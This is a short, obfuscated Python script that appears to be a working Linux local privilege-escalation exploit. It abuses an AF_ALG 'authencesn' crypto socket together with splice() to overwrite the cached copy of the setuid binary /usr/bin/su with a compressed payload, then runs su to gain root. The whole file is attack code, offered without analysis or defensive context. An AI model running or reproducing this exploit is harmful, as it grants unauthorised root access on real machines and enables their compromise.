#!/usr/bin/env python3
import os as g,zlib,socket as s,ctypes as t
l=t.c_longlong;C=t.CDLL(None);C.splice.argtypes=[t.c_int,t.POINTER(l),t.c_int,t.POINTER(l),t.c_size_t,t.c_uint]
def d(x):return bytes.fromhex(x)
def c(f,n,c):
 a=s.socket(38,5,0);a.bind(("aead","authencesn(hmac(sha256),cbc(aes))"));h=279;v=a.setsockopt;v(h,1,d('0800010000000010'+'0'*64));v(h,5,b'\0\0\0\0');u,_=a.accept();o=n+4;i=d('00');u.sendmsg([b"A"*4+c],[(h,3,i*4),(h,2,b'\x10'+i*19),(h,4,b'\x08'+i*3)],32768);r,w=g.pipe();p=t.byref;C.splice(f,p(l(0)),w,None,o,0);C.splice(r,None,u.fileno(),None,o,0)
 try:u.recv(8+n,s.MSG_DONTWAIT)
 except:0
f=g.open("/usr/bin/su",0);i=0;e=zlib.decompress(d("78daab77f57163626464800126063b0610af82c101cc7760c0040e0c160c301d209a154d16999e07e5c1680601086578c0f0ff864c7e568f5e5b7e10f75b9675c44c7e56c3ff593611fcacfa499979fa4989c5190c00347b1196"))
while i<len(e):c(f,i,e[i:i+4]);i+=4
g.system("su")
